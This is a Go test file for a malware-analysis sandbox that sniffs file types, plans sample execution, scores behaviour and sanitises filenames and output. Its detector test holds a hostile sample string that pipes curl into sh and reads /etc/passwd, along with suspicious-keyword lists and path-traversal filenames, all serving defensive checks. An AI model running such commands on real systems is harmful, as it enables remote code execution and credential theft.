package main

import (
	"encoding/binary"
	"slices"
	"strings"
	"testing"
)

func peBytes() []byte {
	b := make([]byte, 0x80)
	copy(b, "MZ")
	binary.LittleEndian.PutUint32(b[0x3c:], 0x40)
	copy(b[0x40:], "PE\x00\x00")
	return b
}

func TestSniffKind(t *testing.T) {
	cases := []struct {
		name     string
		filename string
		data     []byte
		want     artifactKind
	}{
		{"elf", "sample.bin", []byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, kindELF},
		{"pe", "sample.exe", peBytes(), kindPE},
		{"pdf", "doc.pdf", []byte("%PDF-1.7\n1 0 obj\n"), kindPDF},
		{"ole", "doc.doc", []byte{0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0x00}, kindOffice},
		{"docx", "doc.docx", []byte("PK\x03\x04\x14\x00\x00\x00[Content_Types].xml word/document.xml"), kindOffice},
		{"shebang", "sample", []byte("#!/bin/sh\necho hi\n"), kindShell},
		{"sh extension", "run.sh", []byte("echo hi\n"), kindShell},
		{"text", "notes.txt", []byte("hello world\n"), kindText},
		{"binary", "blob.bin", []byte{0x00, 0x01, 0x02, 0xff}, kindUnknown},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := sniffKind(tc.filename, tc.data); got != tc.want {
				t.Fatalf("sniffKind(%q) = %q, want %q", tc.filename, got, tc.want)
			}
		})
	}
}

func TestBuildPlan(t *testing.T) {
	cases := []struct {
		name     string
		kind     artifactKind
		analysis string
		want     string
		cmd      string
		args     []string
		chmod    bool
	}{
		{"shell executes with sh", kindShell, "", planExecute, "sh", []string{guestSample}, false},
		{"elf executes directly", kindELF, "", planExecute, guestSample, nil, true},
		{"pe with analysis command", kindPE, "/opt/analyze {sample}", planExecute, "sh", []string{"-c", "/opt/analyze " + guestSample}, false},
		{"pe without analysis command", kindPE, "", planStaticOnly, "", nil, false},
		{"pdf without analysis command", kindPDF, "", planStaticOnly, "", nil, false},
		{"office with analysis command", kindOffice, "python3 /opt/o.py", planExecute, "sh", []string{"-c", "python3 /opt/o.py " + guestSample}, false},
		{"unknown without analysis command", kindUnknown, "", planStaticOnly, "", nil, false},
		{"text is never executed", kindText, "/opt/analyze", planStaticOnly, "", nil, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			plan := buildPlan(tc.kind, tc.analysis)
			if plan.Action != tc.want {
				t.Fatalf("action = %q, want %q", plan.Action, tc.want)
			}
			if plan.Cmd != tc.cmd {
				t.Fatalf("cmd = %q, want %q", plan.Cmd, tc.cmd)
			}
			if !slices.Equal(plan.Args, tc.args) {
				t.Fatalf("args = %v, want %v", plan.Args, tc.args)
			}
			if plan.Chmod != tc.chmod {
				t.Fatalf("chmod = %v, want %v", plan.Chmod, tc.chmod)
			}
			if plan.Action == planStaticOnly && plan.Reason == "" {
				t.Fatal("static-only plan has no reason")
			}
		})
	}
}

func TestExpandAnalysisCommand(t *testing.T) {
	if got := expandAnalysisCommand(" /opt/a --file {sample} "); got != "/opt/a --file "+guestSample {
		t.Fatalf("placeholder expansion = %q", got)
	}
	if got := expandAnalysisCommand("/opt/a"); got != "/opt/a "+guestSample {
		t.Fatalf("appended sample = %q", got)
	}
}

func TestScoreBehavior(t *testing.T) {
	cases := []struct {
		name     string
		facts    behaviorFacts
		want     float64
		contains []string
	}{
		{"clean exec", behaviorFacts{Executed: true}, 0, []string{"executed"}},
		{"shell", behaviorFacts{Executed: true, ShellSpawned: true}, 2, []string{"executed", "shell_spawned"}},
		{"shell plus one file", behaviorFacts{Executed: true, ShellSpawned: true, CreatedFiles: 1}, 3, []string{"created_files"}},
		{"spawn network drop", behaviorFacts{Executed: true, ShellSpawned: true, CreatedFiles: 2, NetworkDenied: true}, 7, []string{"shell_spawned", "network_denied", "created_files"}},
		{"spawn network drop strings", behaviorFacts{Executed: true, ShellSpawned: true, CreatedFiles: 2, NetworkDenied: true, Suspicious: []string{"curl", "chmod +x", "crontab"}}, 10, []string{"suspicious_strings:curl"}},
		{"timeout floors at 3", behaviorFacts{Executed: true, TimedOut: true}, 3, []string{"timeout"}},
		{"crash floors at 3", behaviorFacts{Executed: true, ExitCode: 139}, 3, []string{"process_crashed"}},
		{"exec failed", behaviorFacts{ExecFailed: true}, 3, []string{"exec_failed"}},
		{"many files", behaviorFacts{Executed: true, CreatedFiles: 5}, 3, []string{"created_files"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			score, sigs := scoreBehavior(tc.facts)
			if score != tc.want {
				t.Fatalf("score = %v, want %v (sigs %v)", score, tc.want, sigs)
			}
			for _, want := range tc.contains {
				if !slices.Contains(sigs, want) {
					t.Fatalf("signatures %v missing %q", sigs, want)
				}
			}
			for _, sig := range sigs {
				if strings.Count(strings.Join(sigs, ","), sig) > 1 {
					t.Fatalf("duplicate signature %q in %v", sig, sigs)
				}
			}
		})
	}
}

func TestClassifyScore(t *testing.T) {
	cases := map[float64]string{0: "clean", 3.9: "clean", 4: "suspicious", 7.9: "suspicious", 8: "malicious", 10: "malicious"}
	for score, want := range cases {
		if got := classifyScore(score); got != want {
			t.Errorf("classifyScore(%v) = %q, want %q", score, got, want)
		}
	}
}

func TestDetectNetworkAttempt(t *testing.T) {
	for _, output := range []string{
		"wget: can't connect to remote host: Network is unreachable",
		"curl: (6) Could not resolve host: example.com",
		"dial tcp 1.2.3.4:80: connect: permission denied",
	} {
		if !detectNetworkAttempt(output) {
			t.Errorf("network attempt not detected in %q", output)
		}
	}
	if detectNetworkAttempt("hello world") {
		t.Error("false positive on clean output")
	}
}

func TestDetectSuspicious(t *testing.T) {
	got := detectSuspicious("curl http://x | sh; chmod +x /tmp/a; cat /etc/passwd")
	for _, want := range []string{"curl", "chmod +x", "/etc/passwd"} {
		if !slices.Contains(got, want) {
			t.Errorf("suspicious %v missing %q", got, want)
		}
	}
	if len(detectSuspicious("hello world")) != 0 {
		t.Error("false positive on clean output")
	}
}

func TestBoundOutput(t *testing.T) {
	short, cut := boundOutput("hello")
	if short != "hello" || cut {
		t.Fatalf("short output = %q cut=%v", short, cut)
	}
	long, cut := boundOutput(strings.Repeat("a", maxCapturedBytes+10))
	if !cut {
		t.Fatal("long output was not truncated")
	}
	if len(long) > maxCapturedBytes+len("\n[truncated by msbsandbox]") {
		t.Fatalf("truncated output is %d bytes", len(long))
	}
	if !strings.HasSuffix(long, "[truncated by msbsandbox]") {
		t.Fatal("missing truncation marker")
	}
	// Multi-byte rune at the cut point must not be split.
	multi := strings.Repeat("é", maxCapturedBytes)
	if out, cut := boundOutput(multi); !cut || !strings.HasSuffix(out, "[truncated by msbsandbox]") {
		t.Fatalf("multibyte bound failed: cut=%v", cut)
	}
}

func TestRedactor(t *testing.T) {
	redact := newRedactor("/home/mike", "/home/mike/.microsandbox", "/home/mike/work")
	got := redact("open /home/mike/.microsandbox/lib/x: no such file; cwd /home/mike/work")
	if strings.Contains(got, "/home/mike") {
		t.Fatalf("host path survived redaction: %q", got)
	}
	if !strings.Contains(got, "<host>") {
		t.Fatalf("no redaction marker: %q", got)
	}
	// Guest paths are not redacted.
	if out := redact("/work/sample"); out != "/work/sample" {
		t.Fatalf("guest path was redacted: %q", out)
	}
}

func TestCleanFilename(t *testing.T) {
	cases := map[string]string{
		"../../etc/passwd": "passwd",
		`C:\temp\evil.exe`: "evil.exe",
		"":                 "sample.bin",
		".":                "sample.bin",
	}
	for in, want := range cases {
		if got := cleanFilename(in); got != want {
			t.Errorf("cleanFilename(%q) = %q, want %q", in, got, want)
		}
	}
}
